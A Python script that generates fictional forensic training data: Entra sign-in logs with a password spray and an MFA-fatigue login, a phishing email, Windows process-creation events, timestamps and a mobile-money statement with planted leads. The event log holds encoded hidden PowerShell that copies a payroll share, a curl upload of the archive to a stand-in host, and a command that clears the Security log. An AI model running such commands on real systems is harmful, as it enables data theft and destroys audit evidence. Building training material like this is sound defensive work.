#!/usr/bin/env python3
"""Rebuild the sample data: python samples/make_samples.py

Everything is invented. Addresses come from ranges reserved for documentation
(RFC 5737) and domains use the reserved .example ending. The same seed always
gives the same files, so a change here is easy to review.
"""
import base64
import csv
import json
import random
import uuid
from datetime import datetime, timedelta, timezone
from email.message import EmailMessage
from pathlib import Path

HERE = Path(__file__).parent
EAT = timezone(timedelta(hours=3))
VICTIM = "j.wambua"
ATTACKER, SPRAYER, OFFICE = "203.0.113.77", "203.0.113.201", "192.0.2.10"
STAFF = """a.kamau b.otieno c.wanjiru d.mutua e.achieng f.kiprop g.mwikali h.abdi i.njoroge j.wambua k.chebet
l.omondi m.nyambura n.kariuki o.barasa p.wekesa r.atieno s.maina t.koech w.muthoni a.hassan b.cherono c.odhiambo
d.wairimu e.kilonzo f.adhiambo g.kimani h.jepkosgei i.mwangi j.ouma k.ndungu l.akinyi m.rotich n.wafula o.gathoni
p.musyoka r.njeri s.okoth t.moraa w.kibet""".split()

# Column names, order and spacing as downloaded from the Microsoft Entra portal.
# "Incoming token type" really does appear twice.
ENTRA_COLUMNS = ["Date (UTC)", "Request ID", "User agent", "Correlation ID", "User ID", "User", "Username", "User type",
    "Cross tenant access type", "Incoming token type", "Authentication Protocol", "Unique token identifier",
    "Original transfer method", "Client credential type", "Token Protection - Sign In Session", "Application",
    "Application ID ", "Resource", "Resource ID ", "Resource tenant ID", "Home tenant ID", "Home tenant name",
    "IP address", "Location", "Status", "Sign-in error code", "Failure reason", "Client app", "Device ID", "Browser",
    "Operating System", "Compliant", "Managed", "Join Type", "Multifactor authentication result",
    "Multifactor authentication auth method", "Multifactor authentication auth detail", "Authentication requirement",
    "Sign-in identifier", "IP address (seen by resource)", "Through Global Secure Access",
    "Global Secure Access IP address", "Autonomous system number", "Flagged for review", "Token issuer type",
    "Incoming token type", "Token issuer name", "Latency", "Conditional Access", "Managed Identity type",
    "Associated Resource Id", "Federated Token Id", "Federated Token Issuer"]


def signins():
    """Two weeks of cloud sign-ins, in the full layout of a Microsoft Entra download."""
    rng = random.Random(20260105)
    rows = []
    desktop = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{0}.0.0.0 Safari/537.36{1}")
    phone = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.6 Mobile/15E148 Safari/604.1"
    edge = (desktop.format(143, " Edg/143.0.0.0"), "Edge 143.0.0", "Windows10")
    chrome = (desktop.format(143, ""), "Chrome 143.0.0", "Windows10")
    mobile = (phone, "Mobile Safari 18.6", "Ios 18.6")
    reasons = {0: "Other.", 50126: "Error validating credentials due to invalid username or password.",
               50074: "Strong Authentication is required.", 50055: "The password is expired.",
               50053: "The account is locked, you've tried to sign in too many times with an incorrect user ID or password.",
               500121: "Authentication failed during strong authentication request."}
    nairobi, abroad = "Nairobi, Nairobi Area, KE", "Amsterdam, Noord-Holland, NL"

    def guid():
        return str(uuid.UUID(int=rng.getrandbits(128), version=4))

    apps = {name: guid() for name in ["Office 365 Exchange Online", "Microsoft Teams", "Office 365 SharePoint Online", "OfficeHome", "Microsoft Office"]}
    tenant, graph = guid(), guid()
    ids = {user: guid() for user in STAFF + ["svc-reports"]}
    laptops = {user: guid() for user in STAFF}
    device = {user: edge if rng.random() < 0.7 else chrome for user in STAFF}
    home = {user: f"198.51.100.{20 + n}" for n, user in enumerate(STAFF)}
    network = {OFFICE: 64496, ATTACKER: 64511, SPRAYER: 64511}  # numbers reserved for documentation (RFC 5398)

    def add(when, user, ip, code=0, place=nairobi, client=None, app=None, mfa=("", "", ""), managed=True):
        app = app or rng.choice(list(apps)[:4])
        agent, browser, system = client or device.get(user, ("python-requests/2.32.3", "Python Requests 2.32", ""))
        managed = managed and user in laptops and client is None
        status = {0: "Success", 50074: "Interrupted"}.get(code, "Failure")
        name = f"{user}@corp.example"
        rows.append([when.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"), guid(), agent, guid(), ids[user],
            user.replace(".", " ").title(), name, "Member", "None", "None", "None", guid().replace("-", "")[:22], "None",
            "None", "Unbound", app, apps[app], "Microsoft Graph", graph, tenant, tenant, "Corp Logistics", ip, place, status,
            code, reasons[code], "Browser" if browser[0] != "P" else "Mobile Apps and Desktop clients",
            laptops[user] if managed else "", browser, system, str(managed), str(managed),
            "Microsoft Entra joined" if managed else "", *mfa,
            "Multifactor authentication" if mfa[0] else "Single-factor authentication", name, "", "No", "",
            network.get(ip, 64500), "No", "Microsoft Entra ID", "None", "", rng.randint(70, 900),
            "Success" if code == 0 else "Failure" if code == 50074 else "Not Applied", "", "", "", ""])

    moved = ("MFA requirement satisfied by claim in the token", "", "")
    pushed = ("MFA completed in Azure AD", "Mobile app notification", "")
    first = datetime(2025, 12, 29, tzinfo=EAT)
    for day in [n for n in range(12) if n not in (3, 5, 6)]:  # no public holiday or weekend work
        morning = first + timedelta(days=day)
        for user in STAFF:
            if rng.random() < (0.35 if day < 4 else 0.06):
                continue  # on leave, more often between the holidays
            start = morning + timedelta(hours=7, minutes=rng.randint(20, 130), seconds=rng.randint(0, 59))
            if rng.random() < 0.08:  # an ordinary mistyped password
                add(start - timedelta(seconds=rng.randint(15, 60)), user, OFFICE, 50126)
            if rng.random() < 0.12:
                add(start - timedelta(seconds=9), user, OFFICE, 50074)
            add(start, user, OFFICE, mfa=pushed if rng.random() < 0.2 else moved)
            for _ in range(rng.randint(0, 3)):
                add(start + timedelta(minutes=rng.randint(30, 480), seconds=rng.randint(0, 59)), user, OFFICE, mfa=moved)
            if rng.random() < 0.15:  # checking mail on a phone, from home
                add(morning + timedelta(hours=19, minutes=rng.randint(10, 150)), user, home[user], client=mobile, mfa=moved)
        # A reporting account that runs every night, as service accounts do.
        add(morning + timedelta(hours=22, seconds=4), "svc-reports", OFFICE, app="Office 365 SharePoint Online")
    # Innocent, although it looks odd: a colleague on a business trip.
    for hour in (9, 14):
        add(first + timedelta(days=10, hours=hour, minutes=12), "l.omondi", "198.51.100.200", place="Kampala, Kampala, UG", mfa=pushed)
    # Innocent, although it looks odd: a phone retrying an expired password until its owner updates it.
    for n in range(6):
        add(first + timedelta(days=9, hours=10, minutes=5, seconds=n * 80), "k.ndungu", OFFICE, 50055, client=mobile)
    add(first + timedelta(days=9, hours=10, minutes=14, seconds=11), "k.ndungu", OFFICE, client=mobile, mfa=pushed)

    # Password spray against many accounts. One is locked and none succeeds.
    spray = datetime(2026, 1, 5, 14, tzinfo=EAT)
    for n, user in enumerate(rng.sample([u for u in STAFF if u != VICTIM], 26)):
        add(spray + timedelta(seconds=n * 37 + rng.randint(0, 9)), user, SPRAYER, 50053 if n == 17 else 50126, abroad,
            (desktop.format(109, ""), "Chrome 109.0.0", "Windows10"))
    # The Midnight Login: a stolen password, then repeated MFA prompts until one is approved.
    night = datetime(2026, 1, 5, 23, 10, 52, tzinfo=timezone.utc)
    client = (desktop.format(142, ""), "Chrome 142.0.0", "Windows10")
    denied = ("MFA denied; user declined the authentication", "Mobile app notification", "")
    ignored = ("MFA denied; user did not respond to mobile app notification", "Mobile app notification", "")
    for seconds, answer in ((0, denied), (32, denied), (66, ignored), (105, denied), (143, denied)):
        add(night + timedelta(seconds=seconds), VICTIM, ATTACKER, 500121, abroad, client, "OfficeHome", answer)
    add(night + timedelta(seconds=186), VICTIM, ATTACKER, 0, abroad, client, "OfficeHome", pushed)

    rows.sort(key=lambda row: row[0], reverse=True)  # downloads list the newest first
    assert all(len(row) == len(ENTRA_COLUMNS) for row in rows)
    with open(HERE / "entra_signins.csv", "w", newline="", encoding="utf-8-sig") as handle:
        writer = csv.writer(handle, lineterminator="\n")
        writer.writerow(ENTRA_COLUMNS)
        writer.writerows(rows)
    # The same night as the portal's JSON download, which nests some fields.
    column = ENTRA_COLUMNS.index
    records = [{
        "id": row[1], "createdDateTime": row[0], "userDisplayName": row[5], "userPrincipalName": row[6], "userId": row[4],
        "appId": row[16], "appDisplayName": row[15], "ipAddress": row[22], "clientAppUsed": row[27], "correlationId": row[3],
        "conditionalAccessStatus": "success" if row[25] == 0 else "notApplied", "isInteractive": True,
        "riskDetail": "none", "riskLevelAggregated": "none", "riskLevelDuringSignIn": "none", "riskState": "none",
        "riskEventTypes": [], "resourceDisplayName": row[17], "resourceId": row[18],
        "status": {"errorCode": row[25], "failureReason": row[26], "additionalDetails": row[column("Multifactor authentication result")] or None},
        "deviceDetail": {"deviceId": row[28], "displayName": "", "operatingSystem": row[30], "browser": row[29],
                         "isCompliant": row[31] == "True", "isManaged": row[32] == "True", "trustType": row[33]},
        "location": dict(zip(("city", "state", "countryOrRegion"), row[23].split(", "))),
    } for row in rows if "2026-01-05T12" <= row[0] <= "2026-01-06T12"]
    (HERE / "entra_signins.json").write_bytes((json.dumps(records, indent=2) + "\n").encode("utf-8"))


def phishing():
    """A complete message with routing headers, a plain part, an HTML part and an attachment."""
    message = EmailMessage()
    for name, value in [
        ("Return-Path", "<accounts@supplier-invoices.example>"),
        ("Received", "from mx01.corp.example (10.20.0.25) by mbx02.corp.example (10.20.0.31) with ESMTPS; Mon, 05 Jan 2026 16:42:09 +0300"),
        ("Received", "from mail.supplier-invoices.example (mail.supplier-invoices.example [203.0.113.140]) by mx01.corp.example with ESMTPS id 4dkR7x2Lq9z3vB for <j.wambua@corp.example>; Mon, 05 Jan 2026 16:42:08 +0300"),
        ("Received", "from [127.0.0.1] (localhost) by mail.supplier-invoices.example with ESMTPA; Mon, 05 Jan 2026 13:42:05 +0000"),
        ("Received-SPF", "SoftFail (mx01.corp.example: domain of transitioning accounts@supplier-invoices.example discourages use of 203.0.113.140 as permitted sender) client-ip=203.0.113.140; helo=mail.supplier-invoices.example;"),
        ("Authentication-Results", "mx01.corp.example; spf=softfail smtp.mailfrom=supplier-invoices.example; dkim=none; dmarc=fail header.from=supplier-invoices.example"),
        ("From", '"Accounts Receivable" <accounts@supplier-invoices.example>'),
        ("Reply-To", "billing-desk@invoice-support.example"),
        ("To", "j.wambua@corp.example"),
        ("Subject", "Overdue invoice INV-20418, action required today"),
        ("Date", "Mon, 05 Jan 2026 16:42:05 +0300"),
        ("Message-ID", "<20260105134205.7F31A2@mail.supplier-invoices.example>"),
        ("X-Mailer", "PHPMailer 6.9.1"),
        ("X-Originating-IP", "[203.0.113.77]"),
        ("X-Spam-Status", "No, score=4.1 required=5.0 tests=HTML_MESSAGE,SPF_SOFTFAIL,DMARC_MISSING"),
    ]:
        message[name] = value
    link = "https://supplier-invoices.example/corp/login?id=INV-20418&u=j.wambua"
    message.set_content(f"Dear customer,\n\nInvoice INV-20418 is 14 days overdue. A late fee applies from midnight.\n\nView the invoice: {link}\n\nAccounts Receivable\n", cte="quoted-printable")
    message.add_alternative(f"""<html><body style="font-family:Arial">
<p>Dear customer,</p><p>Invoice <b>INV-20418</b> is 14 days overdue. A late fee applies from midnight.</p>
<p><a href="{link}">https://portal.corp.example/invoices/INV-20418</a></p>
<img src="https://supplier-invoices.example/t/9f2c.gif" width="1" height="1"></body></html>""", subtype="html", cte="base64")
    pdf = (b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n"
           b"3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 100]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n")
    message.add_attachment(pdf, maintype="application", subtype="pdf", filename="INV-20418.pdf")
    message.set_boundary("----=_Part_81023_1187702.1767620525")
    for part in message.walk():
        if part.get_content_type() == "multipart/alternative":
            part.set_boundary("----=_Part_81024_5520931.1767620525")
    (HERE / "phishing_email.eml").write_bytes(message.as_bytes())


def process_events():
    """Process creation events (4688) laid out like: wevtutil qe Security /f:text"""
    def encode(text):
        return base64.b64encode(text.encode("utf-16-le")).decode()

    system, shell = r"C:\Windows\System32", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    machine, person = ("FIN-WS-07$", "0x3E7"), (VICTIM, "0x5E3A91C")
    inventory = encode("Get-CimInstance Win32_LogicalDisk | Select-Object DeviceID,FreeSpace | ConvertTo-Json")
    search = encode(r'whoami /groups; net group "Finance" /domain; Get-ChildItem \\FIN-SRV-02\Payroll$ -Recurse | Select-Object FullName,Length')
    outer = encode("powershell.exe -NoP -EncodedCommand " + encode(
        r"Copy-Item \\FIN-SRV-02\Payroll$\2025 C:\Users\Public\tmp -Recurse"))
    events = [
        ("20:00:03", machine, rf"{system}\taskhostw.exe", rf"{system}\svchost.exe", "taskhostw.exe"),
        ("20:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("20:31:44", machine, rf"{system}\SearchProtocolHost.exe", rf"{system}\SearchIndexer.exe", "SearchProtocolHost.exe Global_UsGthrFltPipeMssGthrPipe_S-1-5-18"),
        ("21:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("22:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("23:15:00", machine, shell, r"C:\Program Files\MonitorAgent\agent.exe", f"powershell.exe -NonInteractive -ExecutionPolicy Bypass -EncodedCommand {inventory}"),
        ("23:21:34", person, rf"{system}\userinit.exe", rf"{system}\winlogon.exe", rf"{system}\userinit.exe"),
        ("23:21:35", person, r"C:\Windows\explorer.exe", rf"{system}\userinit.exe", r"C:\Windows\Explorer.EXE"),
        ("23:22:10", person, r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", r"C:\Windows\explorer.exe", '"msedge.exe" --no-startup-window --win-session-start'),
        ("23:29:10", person, shell, r"C:\Windows\explorer.exe", f"powershell.exe -NoP -W Hidden -Enc {search}"),
        ("23:29:11", person, rf"{system}\whoami.exe", shell, '"C:\\Windows\\system32\\whoami.exe" /groups'),
        ("23:29:12", person, rf"{system}\net.exe", shell, '"C:\\Windows\\system32\\net.exe" group Finance /domain'),
        ("23:30:58", machine, rf"{system}\wuauclt.exe", rf"{system}\svchost.exe", "wuauclt.exe /RunHandlerComServer"),
        ("23:34:05", person, shell, r"C:\Windows\explorer.exe", f"powershell.exe -w hidden -e {outer}"),
        ("23:38:09", person, r"C:\Program Files\7-Zip\7z.exe", shell, r"7z.exe a -tzip C:\Users\Public\docs.zip C:\Users\Public\tmp\*"),
        ("23:51:40", person, rf"{system}\curl.exe", shell, "curl.exe https://files.cloud-drop.example/"),
        ("23:52:19", person, rf"{system}\curl.exe", shell, r"curl.exe -F file=@C:\Users\Public\docs.zip https://files.cloud-drop.example/upload"),
        ("00:05:27", (VICTIM, "0x5E3A8F7"), rf"{system}\wevtutil.exe", shell, "wevtutil.exe cl Security"),
    ]
    # Background noise. Most of a real log is this.
    rng = random.Random(4688)
    noise = [
        (rf"{system}\svchost.exe", rf"{system}\services.exe", rf"{system}\svchost.exe -k netsvcs -p -s {{}}", ["Schedule", "wuauserv", "BITS", "Appinfo", "gpsvc"]),
        (rf"{system}\backgroundTaskHost.exe", rf"{system}\svchost.exe", '"backgroundTaskHost.exe" -ServerName:{}.wwa', ["App", "CortanaUI", "ShellFeedsUI"]),
        (rf"{system}\conhost.exe", rf"{system}\svchost.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", [""]),
        (r"C:\Program Files\MonitorAgent\agent.exe", rf"{system}\services.exe", '"C:\\Program Files\\MonitorAgent\\agent.exe" --check {}', ["disk", "memory", "services"]),
        (rf"{system}\wbem\WmiPrvSE.exe", rf"{system}\svchost.exe", rf"{system}\wbem\wmiprvse.exe -secured -Embedding", [""]),
        (rf"{system}\MpSigStub.exe", rf"{system}\wuauclt.exe", r"C:\Windows\system32\MpSigStub.exe /stub 1.1.24010.2001 /payload 1.443.512.0", [""]),
    ]
    for _ in range(220):
        minute = rng.randint(0, 299)  # 19:00 to 23:59 UTC
        process, parent, command, choices = rng.choice(noise)
        events.append((f"{19 + minute // 60:02}:{minute % 60:02}:{rng.randint(0, 59):02}", machine, process, parent, command.replace("{}", rng.choice(choices))))
    events.sort(key=lambda event: (event[0] < "12", event[0]))
    running = {}
    blocks = []
    for number, (clock, (account, logon), process, parent, command) in enumerate(events):
        own = account.endswith("$")
        sid = "S-1-5-18" if own else "S-1-5-21-3623811015-3361044348-30300820-1147"
        elevated = own or logon == "0x5E3A8F7"
        pid = hex(4 * rng.randint(400, 6000))
        parent_id = running.get(parent) or running.setdefault(parent, hex(4 * rng.randint(100, 399)))
        running[process] = pid
        blocks.append(f"""Event[{number}]:
  Log Name: Security
  Source: Microsoft-Windows-Security-Auditing
  Date: {"2026-01-06" if clock < "12" else "2026-01-05"}T{clock}.{rng.randint(0, 9999999):07}Z
  Event ID: 4688
  Task: Process Creation
  Level: Information
  Opcode: Info
  Keyword: Audit Success
  User: N/A
  User Name: N/A
  Computer: FIN-WS-07.corp.example
  Description:
A new process has been created.

Creator Subject:
\tSecurity ID:\t\t{sid}
\tAccount Name:\t\t{account}
\tAccount Domain:\t\tCORP
\tLogon ID:\t\t{logon}

Target Subject:
\tSecurity ID:\t\tS-1-0-0
\tAccount Name:\t\t-
\tAccount Domain:\t\t-
\tLogon ID:\t\t0x0

Process Information:
\tNew Process ID:\t\t{pid}
\tNew Process Name:\t{process}
\tToken Elevation Type:\t{"%%1936" if own else "%%1937" if elevated else "%%1938"}
\tMandatory Label:\t\t{"S-1-16-16384" if own else "S-1-16-12288" if elevated else "S-1-16-8192"}
\tCreator Process ID:\t{parent_id}
\tCreator Process Name:\t{parent}
\tProcess Command Line:\t{command}
""")
    (HERE / "security_4688.txt").write_bytes(("\n".join(blocks)).encode("utf-8"))


def timestamps():
    """The same few minutes as different artefacts record them."""
    def since(year, units, text):
        delta = datetime.fromisoformat(text + "+00:00") - datetime(year, 1, 1, tzinfo=timezone.utc)
        return (delta.days * 86400 + delta.seconds) * units + delta.microseconds * units // 10**6

    lines = ["# value  where it was found"]
    for value, source in [
        (since(1601, 10**6, "2026-01-05T13:47:42.318000"), "Chrome History, visits.visit_time (WebKit)"),
        (since(1601, 10**7, "2026-01-05T23:38:10.447182"), "NTFS $MFT, docs.zip created (FILETIME)"),
        (since(1970, 10**3, "2026-01-05T23:52:19.204000"), "Web proxy JSON log, event time (Unix milliseconds)"),
        (since(2001, 1, "2026-01-05T23:13:58"), "iPhone notification for the approved MFA prompt (Apple Cocoa)"),
        (since(1970, 1, "2026-01-06T00:05:27"), "Linux log server, message received (Unix seconds)"),
        (since(1, 10**7, "2026-01-05T23:14:06"), "VPN client database, session start (.NET ticks)"),
    ]:
        lines.append(f"{value}  {source}")
    # The registry stores the same kind of value as raw bytes, lowest byte first.
    shutdown = since(1601, 10**7, "2026-01-05T15:02:41.330000")
    lines.append(f"0x{shutdown.to_bytes(8, 'little').hex()}  Registry, ShutdownTime (FILETIME, bytes as shown in a hex viewer)")
    (HERE / "artefact_timestamps.txt").write_bytes(("\n".join(lines) + "\n").encode("utf-8"))


def mobile_money():
    """Three months of a mobile money statement, as a PDF and as a CSV.

    The provider, people, shops, numbers and charges are all invented. The
    surnames are Swahili words such as mfano (example) and sampuli (sample).
    """
    rng = random.Random(254)
    first, last = datetime(2025, 10, 1), datetime(2025, 12, 31)
    friends = [("BARAKA MFANO", "2547******011"), ("Neema Sampuli", "07******012"), ("juma kielelezo", "2547******013"),
               ("AMANI JARIBIO", "07******014"), ("Subira Mfano", "2547******015"), ("IMANI SAMPULI", "07******016")]
    group = [(f"{name} {'MFANO' if n % 2 else 'SAMPULI'}", f"{'2547' if n % 3 else '07'}******0{20 + n}") for n, name in enumerate(
        "FARAJA TUMAINI REHEMA BAHATI SALAMA FURAHA ZAWADI PENDO SHUKURU RAHA MALAIKA UPENDO".split())]
    shops = ["DUKA LA MFANO", "SAMPULI GROCERS", "Kielelezo Cafe", "JARIBIO CHEMIST - MTAA WA MFANO", "MFANO FUEL STATION LTD - SAMPULI ROAD"]

    def step(amount, table):
        return next((fee for limit, fee in table if amount <= limit), table[-1][1])

    send_fee = [(100, 0), (500, 6), (1000, 12), (2500, 30), (5000, 55), (10000, 90), (20000, 105), (250000, 110)]
    cash_fee = [(2500, 30), (5000, 70), (10000, 115), (20000, 185), (35000, 200), (50000, 280)]
    bill_fee = [(100, 0), (1000, 5), (5000, 20), (20000, 60), (250000, 100)]
    events = []

    def add(when, kind, text, paid_in=0, paid_out=0, fee=0, fee_text="", hide=False):
        events.append((when, kind, text, paid_in, paid_out, fee, fee_text, hide))

    def send(when, who, amount, **more):
        add(when, "SEND MONEY:", f"Customer Transfer to - {who[1]} {who[0]}", 0, amount, step(amount, send_fee), "Customer Transfer of Funds Charge", **more)

    def receive(when, who, amount):
        add(when, "RECEIVED MONEY:", f"Funds received from - {who[1]} {who[0]}", amount)

    def bill(when, number, name, amount, account):
        style = "Pay Bill Online to" if account else "Pay Bill to"
        add(when, "LIPA NA MFANO (PAYBILL):", f"{style} {number} - {name} Acc. {account}".rstrip(), 0, amount, step(amount, bill_fee), "Pay Bill Charge")

    def cash(when, till, name, amount):
        add(when, "AGENT WITHDRAWAL:", f"Customer Withdrawal At Agent Till {till} - {name}", 0, amount, step(amount, cash_fee), "Withdrawal Charge")

    def at(day, hour=None, spread=59):
        return day.replace(hour=rng.randint(7, 20) if hour is None else hour, minute=rng.randint(0, spread), second=rng.randint(0, 59))

    day = first
    while day <= last:
        for _ in range(rng.choice([0, 1, 1, 2])):
            choice = rng.random()
            if choice < 0.45:
                n = rng.randrange(len(shops))
                add(at(day), "LIPA NA MFANO (BUY GOODS):", f"Merchant Payment to 000{4100 + n} - {shops[n]}", 0, rng.randint(6, 90) * 10)
            elif choice < 0.62:
                add(at(day), "OTHERS:", "Airtime Purchase", 0, rng.choice([20, 50, 50, 100]))
            elif choice < 0.80:
                send(at(day), rng.choice(friends), rng.randint(2, 25) * 100)
            elif choice < 0.92:
                receive(at(day), rng.choice(friends), rng.randint(2, 30) * 100)
            else:
                who = rng.choice(friends)
                amount = rng.randint(5, 40) * 10
                add(at(day), "SEND MONEY:", f"Customer Payment to Small Business to - {who[1]} {who[0]}", 0, amount, step(amount, send_fee), "Customer Transfer of Funds Charge")
        if day.day == 28:  # salary, then the month's bills: innocent
            add(at(day, 6), "OTHERS:", "Salary Payment from 000100 - MFANO LOGISTICS LTD", 64500)
            bill(at(day, 18), "000210", "SAMPULI POWER", rng.randint(18, 26) * 100, "00001234")
        if day.day == 5:  # rent, the same every month: innocent
            bill(at(day, 9), "000220", "KIELELEZO HOMES", 18000, "HOUSE 0")
        if day.day == 15:  # cash takings paid in at an agent: innocent
            add(at(day, 17), "AGENT DEPOSIT:", "Deposit of Funds at Agent Till 0005300 - WAKALA WA SAMPULI", rng.randint(4, 9) * 1000)
        if day.day == 8:
            bill(at(day, 20), "000230", "JARIBIO INTERNET", 2999, "")
        if day.day == 10:  # a savings group pays in and one member collects: innocent, although it looks like pass-through
            for who in group:
                receive(at(day, rng.choice([8, 9, 10, 11, 12])), who, 1000)
            send(at(day, 14), group[(day.month - 10) * 4], 12000)
        day += timedelta(days=1)
    # Lead 1: a large sum from a new sender leaves in similar amounts through different agents the same afternoon.
    receive(datetime(2025, 11, 19, 12, 41, 7), ("TAJIRI JARIBIO", "07******071"), 180000)
    for n, (hour, minute, amount) in enumerate([(13, 22, 29500), (13, 58, 29800), (14, 31, 29500), (15, 9, 29900), (15, 47, 29600), (16, 26, 29700)]):
        cash(datetime(2025, 11, 19, hour, minute, 11 + n * 7), f"000{5200 + n}", f"WAKALA WA MFANO {n + 1}", amount)
    # Lead 2: money that arrives and leaves within minutes, to someone never paid before.
    receive(datetime(2025, 12, 2, 22, 14, 36), ("HARAKA SAMPULI", "2547******081"), 95000)
    send(datetime(2025, 12, 2, 22, 21, 5), ("MGENI KIELELEZO", "07******082"), 94000)
    # Lead 3: this payment happened, but its rows have been taken out of the statement, so the balance jumps.
    send(datetime(2025, 12, 16, 11, 5, 42), ("SIRI JARIBIO", "2547******091"), 7400, hide=True)

    events.sort(key=lambda event: event[0])
    letters = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    balance, rows = 41250.35, []
    types = ["SEND MONEY:", "RECEIVED MONEY:", "AGENT DEPOSIT:", "AGENT WITHDRAWAL:", "LIPA NA MFANO (PAYBILL):", "LIPA NA MFANO (BUY GOODS):", "OTHERS:"]
    totals = {kind: [0, 0] for kind in types}
    for when, kind, text, paid_in, paid_out, fee, fee_text, hide in events:
        # The running part climbs with time and starts again about every ten days, as in the statements seen.
        counter = int((when - first).total_seconds() * 1.85 + 700000) % 36 ** 4
        tail = "".join(letters[counter // 36 ** power % 36] for power in (3, 2, 1, 0))
        # Year, month and day characters as in the layout notes, with final zeros that mark the number as invented.
        receipt = f"{letters[when.year - 2006 + 10]}{letters[when.month + 9]}{letters[when.day]}{rng.choice(letters)}{tail}00"
        parts = [(text, paid_in - paid_out)] + ([(fee_text, -fee)] if fee else [])
        for part, amount in parts:
            balance = round(balance + amount, 2)
            assert balance >= 0, (when, balance)
            total = totals["OTHERS:" if part == fee_text and fee else kind]
            total[0 if amount > 0 else 1] += abs(amount)
            if not hide:
                rows.append([receipt, when.strftime("%Y-%m-%d %H:%M:%S"), part, "Completed",
                             f"{amount:,.2f}" if amount > 0 else "", f"{amount:,.2f}" if amount < 0 else "", f"{balance:,.2f}"])
    rows.reverse()  # newest first
    header = ["Receipt No.", "Completion Time", "Details", "Transaction Status", "Paid In", "Withdrawn", "Balance"]
    with open(HERE / "mobile_money_statement.csv", "w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle, lineterminator="\n")
        writer.writerow(header)
        writer.writerows(rows)
    summary = [[kind, f"{paid[0]:,.2f}", f"{paid[1]:,.2f}"] for kind, paid in totals.items()]
    summary.append(["TOTAL:"] + [f"{sum(paid[n] for paid in totals.values()):,.2f}" for n in (0, 1)])
    statement_pdf(HERE / "mobile_money_statement.pdf", header, rows, summary)


def statement_pdf(path, header, rows, summary):
    """Write the statement with nothing but the standard library, so that it can be rebuilt anywhere."""
    width, height, left = 842, 595, 36  # A4 on its side
    columns = [82, 104, 214, 104, 82, 88, 96]
    edges = [left]
    for column in columns:
        edges.append(edges[-1] + column)
    digit = {",": 278, ".": 278, "-": 333, " ": 278}

    def words(x, y, text, size=8, font="F1", colour="0.09 0.13 0.16", right=False):
        if right:  # only used for amounts, whose character widths are known
            x -= sum(digit.get(c, 556) for c in text) * size / 1000
        safe = text.replace("\\", r"\\").replace("(", r"\(").replace(")", r"\)")
        return f"BT {colour} rg /{font} {size} Tf {x:.2f} {y:.2f} Td ({safe}) Tj ET"

    def wrap(text, limit=36):
        lines = [""]
        for word in text.split():
            if len(lines[-1]) + len(word) + 1 > limit and lines[-1]:
                lines.append("")
            lines[-1] = f"{lines[-1]} {word}".strip()
        return lines

    def table(out, y, header_row, body, edges, amounts):
        """Draw rows until the page is full. Return the next y and the rows left over."""
        def line(y1, y2):
            out.append("0.25 0.37 0.45 RG 0.6 w " + " ".join(f"{x} {y1:.1f} m {x} {y2:.1f} l S" for x in edges) + f" {edges[0]} {y2:.1f} m {edges[-1]} {y2:.1f} l S")
        out.append(f"0.14 0.21 0.25 rg {edges[0]} {y - 16} {edges[-1] - edges[0]} 16 re f")
        for n, text in enumerate(header_row):
            out.append(words(edges[n] + 4, y - 11, text, 8, "F2", "1 1 1"))
        line(y, y - 16)
        y -= 16
        while body:
            cells = [wrap(text) if n == 2 and len(header_row) == 7 else [text] for n, text in enumerate(body[0])]
            tall = 10 * max(map(len, cells)) + 5
            if y - tall < 62:
                break
            for n, lines in enumerate(cells):
                for k, text in enumerate(lines):
                    right = n in amounts
                    out.append(words(edges[n + 1] - 4 if right else edges[n] + 4, y - 10 - 10 * k, text, right=right))
            line(y, y - tall)
            y -= tall
            body = body[1:]
        return y, body

    pages, remaining = [], rows
    while remaining:
        # The mark goes underneath, so that it never hides an entry.
        out = ["q 0.90 0.92 0.93 rg BT /F2 58 Tf 0.891 0.454 -0.454 0.891 150 120 Tm (FICTIONAL SAMPLE DATA) Tj ET Q"]
        y = height - 40
        if not pages:
            out += [words(290, y, "MFANO MONEY STATEMENT", 19, "F2"), words(left, y - 18, "An invented provider. This document was made for software testing and is not a real financial record.", 8.5)]
            facts = [("Customer Name:", "ZAWADI MFANO"), ("Mobile Number:", "07******000"), ("Email Address:", "zawadi@mfano.example"),
                     ("Statement Period:", "01 Oct 2025 - 31 Dec 2025"), ("Request Date:", "31 Dec 2025")]
            for n, (label, value) in enumerate(facts):
                out += [words(left, y - 42 - n * 14, label, 9, "F2"), words(left + 230, y - 42 - n * 14, value, 9)]
            # Real statements carry a stamp and a QR code here. These boxes hold their place and say what this is.
            out.append("0.25 0.37 0.45 RG 1.5 w 440 455 190 70 re S 700 455 70 70 re S")
            out += [words(462, 500, "Sample stamp, not an approval", 10, "F2"), words(462, 482, "Made for software testing", 9), words(712, 494, "No QR code", 8), words(712, 482, "in this sample", 7)]
            out.append(words(385, y - 124, "SUMMARY", 13, "F2"))
            y, _ = table(out, y - 132, ["TRANSACTION TYPE", "PAID IN", "PAID OUT"], summary, [left, left + 460, left + 610, edges[-1]], (1, 2))
            out.append(words(340, y - 20, "DETAILED STATEMENT", 13, "F2"))
            y -= 28
        y, remaining = table(out, y, header, remaining, edges, (4, 5, 6))
        pages.append(out)
    for number, out in enumerate(pages, 1):
        out.append(words(width - 92, height - 22, f"Page {number} of {len(pages)}"))
